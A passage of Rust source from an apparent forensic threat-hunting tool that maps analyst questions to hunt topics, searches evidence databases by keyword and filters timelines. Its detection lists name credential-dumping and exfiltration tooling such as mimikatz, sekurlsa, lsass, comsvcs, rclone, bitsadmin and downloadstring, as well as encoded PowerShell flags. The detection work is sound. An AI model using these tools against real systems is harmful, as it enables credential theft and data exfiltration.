            "Disable-InboxRule".to_string(),
            "Remove-InboxRule".to_string(),
            "InboxRule".to_string(),
            "ForwardTo".to_string(),
            "RedirectTo".to_string(),
            "ForwardAsAttachmentTo".to_string(),
            "DeliverToMailboxAndForward".to_string(),
            "New-TransportRule".to_string(),
            "Set-TransportRule".to_string(),
            "Set-Mailbox".to_string(),
            "Add-MailboxPermission".to_string(),
            "inboxrule".to_string(),
            "inbox rule".to_string(),
            "forwarding".to_string(),
        ]);
    }

    let has_consent = lower.contains("consent")
        || lower.contains("oauth")
        || lower.contains("grant")
        || lower.contains("service principal")
        || lower.contains("app consent");

    if has_consent {
        topics.push("Consent Grants & OAuth Applications");
        patterns.extend([
            "ConsentToApplication".to_string(),
            "Consent to application".to_string(),
            "Add service principal".to_string(),
            "Add app role assignment".to_string(),
            "OAuth2PermissionGrant".to_string(),
            "Application".to_string(),
            "Grant".to_string(),
            "Consent".to_string(),
        ]);
    }

    let has_auth = lower.contains("logon")
        || lower.contains("login")
        || lower.contains("brute")
        || lower.contains("spray")
        || lower.contains("failed")
        || lower.contains("failure")
        || lower.contains("password");

    if has_auth {
        topics.push("Failed Logons & Brute Force");
        patterns.extend([
            "UserLoginFailed".to_string(),
            "4625".to_string(),
            "failure".to_string(),
            "failed".to_string(),
            "invalid credentials".to_string(),
            "bad password".to_string(),
            "UserLoggedIn".to_string(),
        ]);
    }

    let has_powershell = lower.contains("powershell")
        || lower.contains("pwsh")
        || lower.contains("encoded")
        || lower.contains("script");

    if has_powershell {
        topics.push("PowerShell & Script Execution");
        patterns.extend([
            "powershell".to_string(),
            "pwsh".to_string(),
            "-enc".to_string(),
            "-encodedcommand".to_string(),
            "invoke-expression".to_string(),
            "iex".to_string(),
            "downloadstring".to_string(),
            "bypass".to_string(),
            "cmd.exe".to_string(),
        ]);
    }

    let has_creds = lower.contains("mimikatz")
        || lower.contains("lsass")
        || lower.contains("credential")
        || lower.contains("dump");

    if has_creds {
        topics.push("Credential Access & Dumping");
        patterns.extend([
            "mimikatz".to_string(),
            "lsass".to_string(),
            "sekurlsa".to_string(),
            "logonpasswords".to_string(),
            "procdump".to_string(),
            "comsvcs".to_string(),
            "ntdsutil".to_string(),
        ]);
    }

    let has_admin = lower.contains("admin")
        || lower.contains("role")
        || lower.contains("assignment")
        || lower.contains("privilege")
        || lower.contains("escalat")
        || lower.contains("elevation");

    if has_admin {
        topics.push("Privilege Escalation & Admin Roles");
        patterns.extend([
            "Add member to role".to_string(),
            "Add-RoleGroupMember".to_string(),
            "Add-MsolRoleMember".to_string(),
            "New-ManagementRoleAssignment".to_string(),
            "RoleDefinition".to_string(),
            "Company Administrator".to_string(),
            "Global Administrator".to_string(),
            "Privileged Role".to_string(),
            "Elevated".to_string(),
            "Admin".to_string(),
            "Role".to_string(),
            "4728".to_string(),
            "4732".to_string(),
            "4672".to_string(),
        ]);
    }

    let has_users = lower.contains("rogue user")
        || lower.contains("rogue account")
        || lower.contains("new user")
        || lower.contains("create user")
        || lower.contains("user created")
        || lower.contains("add user")
        || lower.contains("password reset")
        || lower.contains("sspr")
        || lower.contains("account manipulation")
        || lower.contains("user modification")
        || (lower.contains("user") && (lower.contains("rogue") || lower.contains("abnormal") || lower.contains("suspicious")));

    if has_users {
        topics.push("Rogue Users & Account Modifications");
        patterns.extend([
            "Add user".to_string(),
            "Create user".to_string(),
            "New-LocalUser".to_string(),
            "New-ADUser".to_string(),
            "UserAccountCreated".to_string(),
            "Account Created".to_string(),
            "4720".to_string(),
            "4722".to_string(),
            "4738".to_string(),
            "Update user".to_string(),
            "Reset password".to_string(),
            "Reset user password".to_string(),
            "Self-service password reset".to_string(),
            "Change user password".to_string(),
            "UserPasswordCredential".to_string(),
            "Set-MsolUserPassword".to_string(),
        ]);
    }

    let has_devices = lower.contains("device")
        || lower.contains("devices")
        || lower.contains("registration")
        || lower.contains("unmanaged")
        || lower.contains("compliant")
        || lower.contains("mdm")
        || lower.contains("workplace");

    if has_devices {
        topics.push("Rogue & Unmanaged Devices");
        patterns.extend([
            "Register device".to_string(),
            "DeviceRegistration".to_string(),
            "Add registered owner to device".to_string(),
            "Add device".to_string(),
            "Join".to_string(),
            "Workplace".to_string(),
            "Device".to_string(),
            "Unregistered".to_string(),
            "Non-compliant".to_string(),
            "NonCompliant".to_string(),
            "Workplace Join".to_string(),
        ]);
    }

    let has_exfil = lower.contains("exfiltration")
        || lower.contains("exfiltrat")
        || lower.contains("data theft")
        || lower.contains("leak")
        || lower.contains("export")
        || lower.contains("upload")
        || lower.contains("rclone")
        || lower.contains("mass download");

    if has_exfil {
        topics.push("Data Exfiltration & Bulk Exports");
        patterns.extend([
            "New-ComplianceSearchAction".to_string(),
            "SearchExport".to_string(),
            "eDiscovery".to_string(),
            "Export".to_string(),
            "MassDownload".to_string(),
            "BulkDownload".to_string(),
            "MailItemsAccessed".to_string(),
            "Download".to_string(),
            "Upload".to_string(),
            "exfiltration".to_string(),
            "exfiltrat".to_string(),
            "curl".to_string(),
            "wget".to_string(),
            "bitsadmin".to_string(),
            "rclone".to_string(),
            "megaclient".to_string(),
            "ftp".to_string(),
            "scp".to_string(),
            "sftp".to_string(),
            "7z".to_string(),
            "rar".to_string(),
            "zip".to_string(),
            "tar".to_string(),
            "compress".to_string(),
            "archive".to_string(),
            "outbound".to_string(),
            "bytes_sent".to_string(),
            "bytes_out".to_string(),
            "POST".to_string(),
            "T1048".to_string(),
            "T1041".to_string(),
            "T1567".to_string(),
            "T1020".to_string(),
        ]);
    }

    let has_comm = lower.contains("communication")
        || lower.contains("communicate")
        || lower.contains("c2")
        || lower.contains("beacon")
        || lower.contains("beaconing")
        || lower.contains("callback")
        || lower.contains("network")
        || lower.contains("traffic")
        || lower.contains("outbound")
        || lower.contains("connection")
        || lower.contains("connect")
        || lower.contains("socket")
        || lower.contains("tunnel")
        || lower.contains("external ip");

    if has_comm {
        topics.push("Adversary Communication & Network Traffic");
        patterns.extend([
            "Network".to_string(),
            "Connection".to_string(),
            "Connect".to_string(),
            "Traffic".to_string(),
            "Outbound".to_string(),
            "External".to_string(),
            "DNS".to_string(),
            "Query".to_string(),
            "Socket".to_string(),
            "Beacon".to_string(),
            "C2".to_string(),
            "Listener".to_string(),
            "Reverse".to_string(),
            "Tunnel".to_string(),
            "HTTP".to_string(),
            "HTTPS".to_string(),
            "POST".to_string(),
            "GET".to_string(),
            "3".to_string(),
            "5156".to_string(),
            "T1071".to_string(),
            "T1095".to_string(),
            "T1572".to_string(),
            "T1573".to_string(),
        ]);
    }

    let has_evasion = lower.contains("defense evasion")
        || lower.contains("evasion")
        || lower.contains("tamper")
        || lower.contains("clear log")
        || lower.contains("disable audit");

    if has_evasion {
        topics.push("Defense Evasion & Tampering");
        patterns.extend([
            "Clear-EventLog".to_string(),
            "wevtutil".to_string(),
            "1102".to_string(),
            "104".to_string(),
            "Stop-Service".to_string(),
            "Set-MpPreference".to_string(),
            "DisableRule".to_string(),
            "DeleteRule".to_string(),
            "Disable-NetFirewallRule".to_string(),
            "Disable user".to_string(),
        ]);
    }

    let has_user_agent = lower.contains("user agent")
        || lower.contains("useragent")
        || lower.contains("abnormal");

    if has_user_agent {
        topics.push("Abnormal User Agents & Automation Tools");
        patterns.extend([
            "python-requests".to_string(),
            "python".to_string(),
            "curl".to_string(),
            "powershell".to_string(),
            "go-http".to_string(),
            "wget".to_string(),
            "postman".to_string(),
            "httpclient".to_string(),
            "headless".to_string(),
        ]);
    }

    let has_general_threat = lower.contains("suspicious")
        || lower.contains("attack")
        || lower.contains("attacks")
        || lower.contains("breach")
        || lower.contains("breaches")
        || lower.contains("threat")
        || lower.contains("threats")
        || lower.contains("compromise")
        || lower.contains("mitre")
        || lower.contains("att&ck");

    if has_general_threat && topics.is_empty() {
        topics.push("Suspicious Threat & Breach Indicators");
        patterns.extend([
            "Add member to role".to_string(),
            "Add user".to_string(),
            "Create user".to_string(),
            "Reset password".to_string(),
            "Register device".to_string(),
            "ConsentToApplication".to_string(),
            "ForwardTo".to_string(),
            "UserLoginFailed".to_string(),
            "powershell".to_string(),
            "-enc".to_string(),
            "mimikatz".to_string(),
            "Elevated".to_string(),
            "4625".to_string(),
            "4720".to_string(),
            "failure".to_string(),
            "failed".to_string(),
        ]);
    }

    // Add query tokens (cleaned of stop words)
    let raw_tokens = extract_timeline_keywords(ask_text);
    for tok in raw_tokens {
        if !patterns.iter().any(|p| p.eq_ignore_ascii_case(&tok)) {
            patterns.push(tok);
        }
    }

    let topic_name = if topics.is_empty() {
        if patterns.is_empty() {
            "Evidence Hunt".to_string()
        } else {
            format!("'{}'", patterns[..patterns.len().min(3)].join("', '"))
        }
    } else {
        topics.join(" & ")
    };

    (topic_name, patterns)
}

pub fn find_hunt_rows(
    conn: &Connection,
    patterns: &[String],
    columns: &[ColumnMeta],
) -> Result<Vec<i64>> {
    if patterns.is_empty() {
        return Ok(Vec::new());
    }

    let mut row_set = std::collections::BTreeSet::new();

    // 1. Check FTS if available
    if table_exists(conn, "rows_fts")? {
        for pat in patterns {
            let escaped = pat.replace('"', "\"\"");
            let queries = [format!("\"{escaped}\""), format!("{escaped}*")];
            for q in &queries {
                if let Ok(mut stmt) = conn.prepare("SELECT rowid FROM rows_fts WHERE rows_fts MATCH ?1 ORDER BY rowid ASC LIMIT 200") {
                    if let Ok(rows) = stmt.query_map([q], |r| r.get::<_, i64>(0)) {
                        for r in rows.flatten() {
                            row_set.insert(r);
                        }
                    }
                }
            }
        }
    }

    // 2. Identify prioritized columns first: operation, auditdata, recordtype, command_line, message, etc.
    let text_cols: Vec<&ColumnMeta> = columns
        .iter()
        .filter(|c| c.inferred_type != "blob")
        .collect();

    let mut prioritized_cols = Vec::new();
    let mut other_cols = Vec::new();

    for col in text_cols {
        let l = col.original_name.to_lowercase();
        if l.contains("operation")
            || l.contains("audit")
            || l.contains("record")
            || l.contains("activity")
            || l.contains("command")
            || l.contains("process")
            || l.contains("message")
            || l.contains("detail")
            || l.contains("param")
            || l.contains("subject")
            || l.contains("destination")
            || l.contains("user")
            || l.contains("account")
            || l.contains("device")
            || l.contains("agent")
            || l.contains("target")
            || l.contains("ip")
        {
            prioritized_cols.push(col);
        } else {
            other_cols.push(col);
        }
    }

    // Scan prioritized columns
    for col in &prioritized_cols {
        let ident = db::quote_ident(&col.sql_name);
        for pat in patterns {
            let like_pat = format!("%{pat}%");
            let sql = format!("SELECT row_num FROM rows WHERE {ident} LIKE ?1");
            if let Ok(mut stmt) = conn.prepare(&sql) {
                if let Ok(rows) = stmt.query_map([&like_pat], |r| r.get::<_, i64>(0)) {
                    for r in rows.flatten() {
                        row_set.insert(r);
                    }
                }
            }
        }
    }

    // If still under 100 rows, check remaining text columns
    if row_set.len() < 100 {
        for col in other_cols.iter().take(20) {
            let ident = db::quote_ident(&col.sql_name);
            for pat in patterns {
                let like_pat = format!("%{pat}%");
                let sql = format!("SELECT row_num FROM rows WHERE {ident} LIKE ?1");
                if let Ok(mut stmt) = conn.prepare(&sql) {
                    if let Ok(rows) = stmt.query_map([&like_pat], |r| r.get::<_, i64>(0)) {
                        for r in rows.flatten() {
                            row_set.insert(r);
                        }
                    }
                }
            }
        }
    }

    // 3. Also check _intel_match table
    if table_exists(conn, "_intel_match")? {
        let sql = "SELECT row_num FROM _intel_match WHERE technique_id = ?1 OR technique_name LIKE ?2";
        for pat in patterns {
            if let Ok(mut stmt) = conn.prepare(sql) {
                let like_pat = format!("%{pat}%");
                if let Ok(rows) = stmt.query_map([pat.as_str(), &like_pat], |r| r.get::<_, i64>(0)) {
                    for r in rows.flatten() {
                        row_set.insert(r);
                    }
                }
            }
        }
    }

    Ok(row_set.into_iter().collect())
}

fn build_hunt_section(
    conn: &Connection,
    columns: &[ColumnMeta],
    topic_name: &str,
    patterns: &[String],
    row_ids: &[i64],
) -> Result<AnalystSection> {
    let mut lines = Vec::new();

    if row_ids.is_empty() {
        let total_rows: i64 = conn
            .query_row("SELECT COUNT(*) FROM rows", [], |r| r.get(0))
            .unwrap_or(0);
        lines.push(AnalystLine {
            text: format!(
                "No events matching '{topic_name}' were identified in this dataset ({total_rows} total rows scanned across all evidence columns)."
            ),
            rows: Vec::new(),
        });
        let sample_pats = patterns.iter().take(6).cloned().collect::<Vec<_>>().join(", ");
        lines.push(AnalystLine {
            text: format!("Patterns evaluated: {sample_pats}."),
            rows: Vec::new(),
        });

        // Show top operations in the file to give the examiner immediate orientation
        let op_col = columns.iter().find(|c| {
            let l = c.original_name.to_lowercase();
            (l.contains("operation") || l.contains("activity") || l.contains("event_name"))
                && !l.contains("hosted")
        });
        if let Some(col) = op_col {
            let ident = db::quote_ident(&col.sql_name);
            let sql = format!(
                "SELECT {ident}, COUNT(*) FROM rows WHERE {ident} IS NOT NULL AND TRIM({ident}) != '' GROUP BY {ident} ORDER BY COUNT(*) DESC LIMIT 5"
            );
            if let Ok(mut stmt) = conn.prepare(&sql) {
                if let Ok(top_ops) = stmt.query_map([], |r| Ok((r.get::<_, String>(0)?, r.get::<_, i64>(1)?))) {
                    let descs: Vec<String> = top_ops.flatten().map(|(op, count)| format!("'{op}' ({count})")).collect();
                    if !descs.is_empty() {
                        lines.push(AnalystLine {
                            text: format!("Top operations recorded in this file: {}.", descs.join(", ")),
                            rows: Vec::new(),
                        });
                    }
                }
            }
        }
        return Ok(AnalystSection {
            heading: format!("Hunt Findings: {topic_name}"),
            lines,
        });
    }

    lines.push(AnalystLine {
        text: format!(
            "Identified {} event(s) matching '{topic_name}' across {} evidence row(s).",
            row_ids.len(),
            row_ids.len()
        ),
        rows: row_ids.to_vec(),
    });

    conn.execute(
        "CREATE TEMP TABLE IF NOT EXISTS _hunt_temp (row_num INTEGER PRIMARY KEY)",
        [],
    )?;
    conn.execute("DELETE FROM _hunt_temp", [])?;
    {
        let mut ins = conn.prepare("INSERT OR IGNORE INTO _hunt_temp (row_num) VALUES (?1)")?;
        for r in row_ids {
            ins.execute([r])?;
        }
    }

    // 1. Group by operation if available
    let op_col = columns.iter().find(|c| {
        let l = c.original_name.to_lowercase();
        (l.contains("operation") || l.contains("activity") || l.contains("event_name") || l.contains("action"))
            && !l.contains("hosted")
    });
    if let Some(col) = op_col {
        let ident = db::quote_ident(&col.sql_name);
        let sql = format!(
            "SELECT r.{ident}, COUNT(*), GROUP_CONCAT(r.row_num)
             FROM _hunt_temp t
             JOIN rows r ON r.row_num = t.row_num
             WHERE r.{ident} IS NOT NULL AND TRIM(r.{ident}) != ''
             GROUP BY r.{ident}
             ORDER BY COUNT(*) DESC LIMIT 8"
        );
        if let Ok(mut stmt) = conn.prepare(&sql) {
            if let Ok(ops) = stmt.query_map([], |r| {
                let op: String = r.get(0)?;
                let count: i64 = r.get(1)?;
                let rows_str: String = r.get(2)?;
                let row_nums: Vec<i64> = rows_str
                    .split(',')
                    .filter_map(|s| s.parse::<i64>().ok())
                    .take(20)
                    .collect();
                Ok((op, count, row_nums))
            }) {
                for item in ops.flatten() {
                    lines.push(AnalystLine {
                        text: format!("Operation '{}': {} event(s).", item.0, item.1),
                        rows: item.2,
                    });
                }
            }
        }
    }

    // 2. Group by user/actor if available
    let user_col = columns.iter().find(|c| {
        let l = c.original_name.to_lowercase();
        (l.contains("user") || l.contains("account") || l.contains("upn") || l.contains("actor"))
            && !l.contains("hosted")
    });
    if let Some(col) = user_col {
        let ident = db::quote_ident(&col.sql_name);
        let sql = format!(
            "SELECT r.{ident}, COUNT(*), GROUP_CONCAT(r.row_num)
             FROM _hunt_temp t
             JOIN rows r ON r.row_num = t.row_num
             WHERE r.{ident} IS NOT NULL AND TRIM(r.{ident}) != ''
             GROUP BY r.{ident}
             ORDER BY COUNT(*) DESC LIMIT 5"
        );
        if let Ok(mut stmt) = conn.prepare(&sql) {
            if let Ok(users) = stmt.query_map([], |r| {
                let user: String = r.get(0)?;
                let count: i64 = r.get(1)?;
                let rows_str: String = r.get(2)?;
                let row_nums: Vec<i64> = rows_str
                    .split(',')
                    .filter_map(|s| s.parse::<i64>().ok())
                    .take(20)
                    .collect();
                Ok((user, count, row_nums))
            }) {
                for item in users.flatten() {
                    lines.push(AnalystLine {
                        text: format!("Associated user/actor '{}': {} event(s).", item.0, item.1),
                        rows: item.2,
                    });
                }
            }
        }
    }

    // 3. Extract rule forwarding / parameter details if present in AuditData or Parameters
    let detail_col = columns.iter().find(|c| {
        let l = c.original_name.to_lowercase();
        l.contains("audit") || l.contains("param") || l.contains("detail") || l.contains("message")
    });
    if let Some(col) = detail_col {
        let ident = db::quote_ident(&col.sql_name);
        let sql = format!(
            "SELECT r.row_num, r.{ident}
             FROM _hunt_temp t
             JOIN rows r ON r.row_num = t.row_num
             WHERE r.{ident} IS NOT NULL AND TRIM(r.{ident}) != ''
             LIMIT 15"
        );
        if let Ok(mut stmt) = conn.prepare(&sql) {
            if let Ok(details) = stmt.query_map([], |r| Ok((r.get::<_, i64>(0)?, r.get::<_, String>(1)?))) {
                for (row_num, text) in details.flatten() {
                    let mut extracted = Vec::new();
                    for key in &["ForwardTo", "RedirectTo", "ForwardAsAttachmentTo", "DeliverToMailboxAndForward", "Name", "RuleName", "TargetUser"] {
                        if let Some(pos) = find_ascii_case_insensitive(&text, key) {
                            let slice = &text[pos..];
                            let snippet: String = slice.chars().take(80).collect();
                            extracted.push(snippet);
                        }
                    }
                    if !extracted.is_empty() {
                        let desc = extracted.join("; ");
                        lines.push(AnalystLine {
                            text: format!("Rule / action detail: {desc}"),
                            rows: vec![row_num],
                        });
                        break;
                    }
                }
            }
        }
    }

    // 4. Check MITRE matches for these rows
    if table_exists(conn, "_intel_match")? {
        let sql = "SELECT m.technique_id, m.technique_name, COUNT(DISTINCT m.row_num), GROUP_CONCAT(DISTINCT m.row_num)
                   FROM _intel_match m
                   JOIN _hunt_temp t ON t.row_num = m.row_num
                   GROUP BY m.technique_id, m.technique_name
                   ORDER BY COUNT(*) DESC LIMIT 4";
        if let Ok(mut stmt) = conn.prepare(sql) {
            if let Ok(techs) = stmt.query_map([], |r| {
                let tid: String = r.get(0)?;
                let tname: String = r.get(1)?;
                let count: i64 = r.get(2)?;
                let rows_str: String = r.get(3)?;
                let row_nums: Vec<i64> = rows_str
                    .split(',')
                    .filter_map(|s| s.parse::<i64>().ok())
                    .take(20)
                    .collect();
                Ok((tid, tname, count, row_nums))
            }) {
                for (tid, tname, count, row_nums) in techs.flatten() {
                    lines.push(AnalystLine {
                        text: format!("MITRE ATT&CK: {tname} ({tid}) — {count} matching row(s)."),
                        rows: row_nums,
                    });
                }
            }
        }
    }

    Ok(AnalystSection {
        heading: format!("Hunt Findings: {topic_name}"),
        lines,
    })
}

pub const MAX_IPC_TIMELINE_EVENTS: usize = 25_000;

fn default_true() -> bool {
    true
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct TimelineFilterOptions {
    #[serde(default)]
    pub include_access_time: bool,
    #[serde(default)]
    pub fse_high_risk_only: bool,
    #[serde(default = "default_true")]
    pub hide_benign_noise: bool,
}

impl Default for TimelineFilterOptions {
    fn default() -> Self {
        Self {
            include_access_time: false,
            fse_high_risk_only: false,
            hide_benign_noise: true,
        }
    }
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct WindowedTimelineBatch {
    pub events: Vec<CorrelatedTimelineEvent>,
    pub total_matched: usize,
    pub truncated: bool,
    pub max_events: usize,
    pub scanned_files: usize,
    #[serde(default)]
    pub hidden_noise_count: usize,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct CaseTimeBounds {
    pub min_epoch_ms: Option<i64>,
    pub max_epoch_ms: Option<i64>,
    pub files_with_timestamps: usize,
}

fn epoch_matches_window(
    epoch_ms: Option<i64>,
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
) -> bool {
    if from_epoch_ms.is_none() && to_epoch_ms.is_none() {
        return true;
    }
    let Some(ep) = epoch_ms else {
        return false;
    };
    if let Some(from) = from_epoch_ms {
        if ep < from {
            return false;
        }
    }
    if let Some(to) = to_epoch_ms {
        if ep > to {
            return false;
        }
    }
    true
}

fn is_candidate_timestamp_column(col: &ColumnMeta) -> bool {
    if col.inferred_type == "blob" {
        return false;
    }
    let lower = col.original_name.to_lowercase();
    let is_excluded = lower.contains("timezone")
        || lower.contains("time_zone")
        || lower.contains("timeout")
        || lower.contains("uptime")
        || lower.contains("runtime")
        || lower.contains("time_taken")
        || lower.contains("timetaken")
        || lower.contains("timedelta")
        || lower.contains("duration")
        || lower.contains("elapsed")
        || lower.contains("offset")
        || lower.contains("dateformat")
        || lower.contains("timestamp_format")
        || lower.contains("monotonic")
        || lower.ends_with("_format")
        || lower == "original_stamp"
        || lower == "stamp_status"
        || lower == "year_hint"
        || lower == "previous_stamp_hint"
        || lower == "update_cache"
        || lower == "validate"
        || lower.starts_with("allow_change")
        || lower == "cache_valid_time";
    if is_excluded {
        return false;
    }
    if col.inferred_type == "timestamp" {
        return true;
    }
    lower.contains("time")
        || lower.contains("date")
        || lower.contains("created")
        || lower.contains("modified")
        || lower.contains("accessed")
        || lower.contains("lastchange")
        || lower.contains("last_change")
        || lower.contains("recordchange")
        || lower.contains("record_change")
        || lower.contains("changed")
        || lower.contains("lastwrite")
        || lower.contains("lastrun")
        || lower.contains("firstrun")
        || lower.contains("installedon")
        || lower.contains("deletedon")
        || lower.contains("last_seen")
        || lower.contains("first_seen")
}

pub(crate) fn is_access_timestamp_name(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    lower.contains("access") || lower == "atime" || lower.ends_with("_atime")
}

pub(crate) fn is_fse_table(columns: &[ColumnMeta]) -> bool {
    let mut has_access = false;
    let mut has_mod_change_create = false;
    for col in columns {
        let lower = col.original_name.to_ascii_lowercase();
        if is_access_timestamp_name(&lower) {
            has_access = true;
        } else if lower.contains("modif")
            || lower.contains("change")
            || lower.contains("creat")
            || lower.contains("birth")
            || lower == "mtime"
            || lower == "ctime"
            || lower.ends_with("_mtime")
            || lower.ends_with("_ctime")
        {
            has_mod_change_create = true;
        }
    }
    has_access && has_mod_change_create
}

fn is_high_risk_fse_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    const HIGH_RISK_SUBSTRINGS: &[&str] = &[
        "/etc/",
        "/tmp/",
        "/var/tmp/",
        "/dev/shm/",
        "/root/",
        "/.ssh/",
        "/opt/",
        "/var/cache/salt",
        "/var/spool/cron",
        "/etc/cron",
        "/usr/local/bin",
        "/lib/systemd/system",
        "/etc/systemd/",
        "\\windows\\temp\\",
        "\\appdata\\",
        "\\programdata\\",
        "\\windows\\system32\\tasks\\",
        "\\startup\\",
    ];
    HIGH_RISK_SUBSTRINGS.iter().any(|p| lower.contains(p))
}

pub(crate) fn fse_path_columns(columns: &[ColumnMeta]) -> Vec<String> {
    columns
        .iter()
        .filter(|col| {
            let lower = col.original_name.to_ascii_lowercase();
            lower.contains("path")
                || lower.contains("filename")
                || lower == "name"
                || lower == "file"
                || col.sql_name == "raw_evidence"
        })
        .map(|col| col.sql_name.clone())
        .collect()
}

fn candidate_timestamp_columns(conn: &Connection, columns: &[ColumnMeta]) -> Vec<String> {
    candidate_timestamp_columns_with_options(conn, columns, true)
}

pub(crate) fn candidate_timestamp_columns_with_options(
    conn: &Connection,
    columns: &[ColumnMeta],
    include_access_time: bool,
) -> Vec<String> {
    let fse = is_fse_table(columns);
    let exclude_access = fse && !include_access_time;
    let mut ts_cols: Vec<String> = Vec::new();
    if let Ok(roles) = load_active_roles(conn) {
        for (role, sql_name) in roles {
            if role == "timestamp" && !ts_cols.contains(&sql_name) {
                let orig = columns
                    .iter()
                    .find(|c| c.sql_name == sql_name)
                    .map(|c| c.original_name.as_str())
                    .unwrap_or(sql_name.as_str());
                if !(exclude_access && is_access_timestamp_name(orig)) {
                    ts_cols.push(sql_name);
                }
            }
        }
    }
    for col in columns {
        if exclude_access && is_access_timestamp_name(&col.original_name) {
            continue;
        }
        if is_candidate_timestamp_column(col) && !ts_cols.contains(&col.sql_name) {
            ts_cols.push(col.sql_name.clone());
        }
    }
    ts_cols
}

fn find_matching_timeline_rows(
    conn: &Connection,
    keywords: &[String],
    columns: &[ColumnMeta],
) -> Result<Vec<i64>> {
    let (rows, _) = find_matching_timeline_rows_bounded(conn, keywords, columns, None, None, None)?;
    Ok(rows)
}

fn find_matching_timeline_rows_bounded(
    conn: &Connection,
    keywords: &[String],
    columns: &[ColumnMeta],
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
    max_events: Option<usize>,
) -> Result<(Vec<i64>, Option<usize>)> {
    find_matching_timeline_rows_bounded_with_options(
        conn,
        keywords,
        columns,
        from_epoch_ms,
        to_epoch_ms,
        max_events,
        &TimelineFilterOptions::default(),
    )
}

fn count_hidden_noise_rows(
    conn: &Connection,
    columns: &[ColumnMeta],
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
) -> usize {
    if !columns.iter().any(|c| c.sql_name == "norm_noise") {
        return 0;
    }
    let has_window = from_epoch_ms.is_some() || to_epoch_ms.is_some();
    if has_window && row_time_available(conn).unwrap_or(false) {
        conn.query_row(
            "SELECT COUNT(*) FROM rows r
             JOIN _row_time rt ON rt.row_num = r.row_num
             WHERE COALESCE(r.norm_noise, '') <> ''
               AND (?1 IS NULL OR rt.epoch_ms >= ?1)
               AND (?2 IS NULL OR rt.epoch_ms <= ?2)",
            rusqlite::params![from_epoch_ms, to_epoch_ms],
            |r| r.get::<_, i64>(0),
        )
        .unwrap_or(0)
        .max(0) as usize
    } else {
        conn.query_row(
            "SELECT COUNT(*) FROM rows WHERE COALESCE(norm_noise, '') <> ''",
            [],
            |r| r.get::<_, i64>(0),
        )
        .unwrap_or(0)
        .max(0) as usize
    }
}

pub(crate) fn row_matches_fse_high_risk(
    conn: &Connection,
    row_num: i64,
    path_cols: &[String],
) -> bool {
    if path_cols.is_empty() {
        return true;
    }
    let exprs: Vec<String> = path_cols
        .iter()
        .map(|c| db::quote_ident(c))
        .collect();
    let sql = format!("SELECT {} FROM rows WHERE row_num = ?1", exprs.join(", "));
    let Ok(mut stmt) = conn.prepare(&sql) else {
        return true;
    };
    let Ok(matched) = stmt.query_row([row_num], |r| {
        for idx in 0..path_cols.len() {
            if let Ok(Some(val)) = r.get::<_, Option<String>>(idx) {
                if is_high_risk_fse_path(&val) {
                    return Ok(true);
                }
            }
        }
        Ok(false)
    }) else {
        return true;
    };
    matched
}

fn find_matching_timeline_rows_bounded_with_options(
    conn: &Connection,
    keywords: &[String],
    columns: &[ColumnMeta],
    from_epoch_ms: Option<i64>,
    to_epoch_ms: Option<i64>,
    max_events: Option<usize>,
    opts: &TimelineFilterOptions,
) -> Result<(Vec<i64>, Option<usize>)> {
    let has_window = from_epoch_ms.is_some() || to_epoch_ms.is_some();
    let has_norm_noise = columns.iter().any(|c| c.sql_name == "norm_noise");
    let exclude_noise = opts.hide_benign_noise && has_norm_noise;
    let is_fse = is_fse_table(columns);
    let filter_high_risk = opts.fse_high_risk_only && is_fse;
    let path_cols = if filter_high_risk {
        fse_path_columns(columns)
    } else {
        Vec::new()
    };

    if keywords.is_empty() {
        let has_time = row_time_available(conn)?;
        let multi_ts_cols = if has_window {
            candidate_timestamp_columns_with_options(conn, columns, opts.include_access_time)
        } else {
            Vec::new()
        };

        // Fast path: single normalized timestamp column uses idx_row_time_epoch directly.
        if has_window && has_time && multi_ts_cols.len() <= 1 && !is_fse && !filter_high_risk {
            let noise_clause = if exclude_noise {
                " AND COALESCE(r.norm_noise, '') = ''"
            } else {
                ""
            };
            let total: i64 = if exclude_noise {
                conn.query_row(
                    "SELECT COUNT(*) FROM _row_time rt
                     JOIN rows r ON r.row_num = rt.row_num
                     WHERE (?1 IS NULL OR rt.epoch_ms >= ?1)
                       AND (?2 IS NULL OR rt.epoch_ms <= ?2)
                       AND COALESCE(r.norm_noise, '') = ''",
                    rusqlite::params![from_epoch_ms, to_epoch_ms],
                    |r| r.get(0),
                )?
            } else {
                conn.query_row(
                    "SELECT COUNT(*) FROM _row_time
                     WHERE (?1 IS NULL OR epoch_ms >= ?1)
                       AND (?2 IS NULL OR epoch_ms <= ?2)",
                    rusqlite::params![from_epoch_ms, to_epoch_ms],
                    |r| r.get(0),
                )?
            };
            let rows: Vec<i64> = if let Some(cap) = max_events {
                let sql = if exclude_noise {
                    format!(
                        "SELECT rt.row_num FROM _row_time rt
                         JOIN rows r ON r.row_num = rt.row_num
                         WHERE (?1 IS NULL OR rt.epoch_ms >= ?1)
                           AND (?2 IS NULL OR rt.epoch_ms <= ?2){noise_clause}
                         ORDER BY rt.epoch_ms ASC, rt.row_num ASC
                         LIMIT ?3"
                    )
                } else {
                    "SELECT row_num FROM _row_time
                     WHERE (?1 IS NULL OR epoch_ms >= ?1)
                       AND (?2 IS NULL OR epoch_ms <= ?2)
                     ORDER BY epoch_ms ASC, row_num ASC
                     LIMIT ?3"
                        .to_string()
                };
                let mut stmt = conn.prepare(&sql)?;
                let res = stmt
                    .query_map(rusqlite::params![from_epoch_ms, to_epoch_ms, cap as i64], |r| r.get(0))?
                    .collect::<rusqlite::Result<Vec<_>>>()?;
                res
            } else {
                let sql = if exclude_noise {
                    format!(
                        "SELECT rt.row_num FROM _row_time rt
                         JOIN rows r ON r.row_num = rt.row_num
                         WHERE (?1 IS NULL OR rt.epoch_ms >= ?1)
                           AND (?2 IS NULL OR rt.epoch_ms <= ?2){noise_clause}
                         ORDER BY rt.epoch_ms ASC, rt.row_num ASC"
                    )
                } else {
                    "SELECT row_num FROM _row_time
                     WHERE (?1 IS NULL OR epoch_ms >= ?1)
                       AND (?2 IS NULL OR epoch_ms <= ?2)
